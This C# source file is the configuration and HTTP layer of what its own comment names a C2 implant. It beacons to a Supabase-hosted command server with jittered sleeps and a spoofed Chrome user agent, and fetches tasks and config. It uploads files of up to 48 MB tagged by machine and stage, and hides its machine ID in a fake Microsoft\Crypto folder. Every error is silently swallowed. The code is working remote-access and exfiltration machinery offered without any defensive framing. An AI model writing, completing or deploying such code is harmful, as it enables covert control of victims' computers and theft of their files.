// Shared build config + HTTP layer.
using System;
using System.Collections.Generic;
using System.IO;
using System.IO.Compression;
using System.Net;
using System.Text;
using System.Threading;

static class C {
    public const string Base = "@@BASE@@";
    public const string Page = "@@PAGE@@";
    public const string Up   = "@@UP@@";
    public const string Pub  = "@@PUB@@";
    public const string Key  = "@@KEY@@";
    public const string Root = "@@ROOT@@";     // https://<ref>.supabase.co/functions/v1/c2

    public const string PathP    = "/p";
    public const string PathS    = "/s";
    public const string PathCfg  = "/cfg";
    public const string PathReg  = "/reg";
    public const string PathTask = "/tasks";
    public const string PathOut  = "/out";
    public const string PathFile = "/file";

    public const int SleepMs   = 60000;
    public const int JitterPct = 40;
    public const int MaxUp     = 48 * 1024 * 1024;
    public const int ShellMs   = 30000;

    public const string UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) " +
        "AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36";

    static readonly Random R = new Random(Guid.NewGuid().GetHashCode());

    static string Dir() {
        string d = Path.Combine(
            Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData),
            "Microsoft", "Crypto");
        try { Directory.CreateDirectory(d); } catch { }
        return d;
    }

    static string _mid;
    public static string Mid {
        get {
            if (_mid != null) return _mid;
            string p = Path.Combine(Dir(), "keys.dat");
            try { if (File.Exists(p)) { string v = File.ReadAllText(p).Trim(); if (v.Length > 8) return _mid = v; } } catch { }
            _mid = H.Safe(Environment.MachineName).ToLowerInvariant() + "-" + Guid.NewGuid().ToString("N").Substring(0, 10);
            try { File.WriteAllText(p, _mid); } catch { }
            return _mid;
        }
    }

    static int _sleep = -1;
    public static int Sleep {
        get {
            if (_sleep > 0) return _sleep;
            string p = Path.Combine(Dir(), "cache.dat");
            try { if (File.Exists(p)) { int v; if (int.TryParse(File.ReadAllText(p).Trim(), out v) && v >= 5000) return _sleep = v; } } catch { }
            return _sleep = SleepMs;
        }
        set {
            _sleep = Math.Max(5000, value);
            try { File.WriteAllText(Path.Combine(Dir(), "cache.dat"), _sleep.ToString()); } catch { }
        }
    }

    public static void Sleep(int baseMs, int jitterMs) {
        int ms = baseMs;
        if (jitterMs > 0) lock (R) ms += R.Next(0, jitterMs);
        if (ms > 0) Thread.Sleep(ms);
    }

    public static int Jit(int ms) { return ms * JitterPct / 100; }
}

static class H {
    static H() {
        try { ServicePointManager.SecurityProtocol = (SecurityProtocolType)3072; } catch { }
        try { ServicePointManager.Expect100Continue = false; } catch { }
        try { ServicePointManager.DefaultConnectionLimit = 8; } catch { }
    }

    static string Slash(string p) { return p.Length > 0 && p[0] == '/' ? p : "/" + p; }

    static HttpWebRequest Pull(string path, int timeout) {
        string q = C.Page.Length > 0 ? "?k=" + Uri.EscapeDataString(C.Page) : "";
        HttpWebRequest r = (HttpWebRequest)WebRequest.Create(C.Base + Slash(path) + q);
        r.UserAgent = C.UA; r.Timeout = timeout; r.ReadWriteTimeout = timeout;
        r.KeepAlive = false; r.Proxy = null; r.AllowAutoRedirect = true;
        return r;
    }

    static HttpWebRequest Api(string path, int timeout) {
        HttpWebRequest r = (HttpWebRequest)WebRequest.Create(C.Root + Slash(path));
        r.UserAgent = C.UA; r.Timeout = timeout; r.ReadWriteTimeout = timeout;
        r.KeepAlive = false; r.Proxy = null; r.AllowAutoRedirect = true;
        if (C.Pub.Length > 0) {
            r.Headers.Add("apikey", C.Pub);
            r.Headers.Add("Authorization", "Bearer " + C.Pub);
        }
        return r;
    }

    static byte[] Read(HttpWebRequest r) {
        using (HttpWebResponse resp = (HttpWebResponse)r.GetResponse())
        using (Stream s = resp.GetResponseStream())
        using (MemoryStream ms = new MemoryStream()) {
            byte[] buf = new byte[81920]; int n;
            while ((n = s.Read(buf, 0, buf.Length)) > 0) ms.Write(buf, 0, n);
            return ms.ToArray();
        }
    }

    public static byte[] Get(string path) {
        for (int i = 0; i < 3; i++) {
            try { byte[] b = Read(Pull(path, 60000)); if (b.Length > 0) return b; }
            catch { C.Sleep(1200 * (i + 1), 800); }
        }
        return null;
    }

    public static string GetText(string path) {
        byte[] b = Get(path);
        return b == null ? null : Encoding.UTF8.GetString(b);
    }

    public static string GetApi(string path) {
        try { return Encoding.UTF8.GetString(Read(Api(path, 30000))); } catch { return null; }
    }

    static void Part(Stream s, string b, string name, string filename, byte[] val) {
        StringBuilder sb = new StringBuilder();
        sb.Append("--").Append(b).Append("\r\nContent-Disposition: form-data; name=\"").Append(name).Append('"');
        if (filename != null) sb.Append("; filename=\"").Append(filename).Append('"');
        sb.Append("\r\nContent-Type: ").Append(filename != null ? "application/octet-stream" : "text/plain; charset=utf-8").Append("\r\n\r\n");
        byte[] h = Encoding.UTF8.GetBytes(sb.ToString());
        s.Write(h, 0, h.Length);
        if (val != null && val.Length > 0) s.Write(val, 0, val.Length);
        s.Write(new byte[] { 13, 10 }, 0, 2);
    }

    public static bool Post(string filename, byte[] data, string machine, string stage) {
        if (data == null) data = new byte[0];
        if (data.Length > C.MaxUp) return false;
        for (int attempt = 0; attempt < 3; attempt++) {
            try {
                string b = "----" + Guid.NewGuid().ToString("N");
                HttpWebRequest r = Api("/up?k=" + Uri.EscapeDataString(C.Key), 180000);
                r.Method = "POST";
                r.ContentType = "multipart/form-data; boundary=" + b;
                using (MemoryStream ms = new MemoryStream()) {
                    Part(ms, b, "machine", null, Encoding.UTF8.GetBytes(machine));
                    Part(ms, b, "stage", null, Encoding.UTF8.GetBytes(stage));
                    Part(ms, b, "file", filename, data);
                    byte[] t = Encoding.ASCII.GetBytes("--" + b + "--\r\n");
                    ms.Write(t, 0, t.Length);
                    r.ContentLength = ms.Length;
                    using (Stream s = r.GetRequestStream()) ms.WriteTo(s);
                }
                using (HttpWebResponse resp = (HttpWebResponse)r.GetResponse())
                    if ((int)resp.StatusCode >= 200 && (int)resp.StatusCode < 300) return true;
            } catch { }
            C.Sleep(2500 * (attempt + 1), 1500);
        }
        return false;
    }

    public static string Json(string path, string body) {
        for (int i = 0; i < 2; i++) {
            try {
                HttpWebRequest r = Api(path, 30000);
                r.Method = "POST";
                r.ContentType = "application/json";
                byte[] d = Encoding.UTF8.GetBytes(body);
                r.ContentLength = d.Length;
                using (Stream s = r.GetRequestStream()) s.Write(d, 0, d.Length);
                return Encoding.UTF8.GetString(Read(r));
            } catch { C.Sleep(1500, 900); }
        }
        return null;
    }

    public static Dictionary<string, string> Cfg() {
        Dictionary<string, string> d = new Dictionary<string, string>(StringComparer.OrdinalIgnoreCase);
        byte[] raw = Get(C.PathCfg);
        if (raw == null) return d;
        foreach (string line in Encoding.UTF8.GetString(raw).Split('\n')) {
            string l = line.Trim();
            if (l.Length == 0 || l[0] == '#') continue;
            int i = l.IndexOf('=');
            if (i <= 0) continue;
            d[l.Substring(0, i).Trim()] = l.Substring(i + 1).Trim();
        }
        return d;
    }

    public static bool Flag(Dictionary<string, string> c, string k) {
        string v; return c.TryGetValue(k, out v) && (v == "1" || v.Equals("true", StringComparison.OrdinalIgnoreCase));
    }

    public static byte[] Gz(byte[] d) {
        using (MemoryStream o = new MemoryStream()) {
            using (GZipStream g = new GZipStream(o, CompressionMode.Compress, true)) g.Write(d, 0, d.Length);
            return o.ToArray();
        }
    }

    public static byte[] Sub(byte[] b, int off, int len) {
        byte[] r = new byte[len]; Buffer.BlockCopy(b, off, r, 0, len); return r;
    }

    public static string Safe(string s) {
        if (string.IsNullOrEmpty(s)) return "unknown";
        StringBuilder sb = new StringBuilder();
        foreach (char ch in s) sb.Append(char.IsLetterOrDigit(ch) || ch == '.' || ch == '-' || ch == '_' ? ch : '_');
        string r = sb.ToString();
        return r.Length > 64 ? r.Substring(0, 64) : r;
    }
}
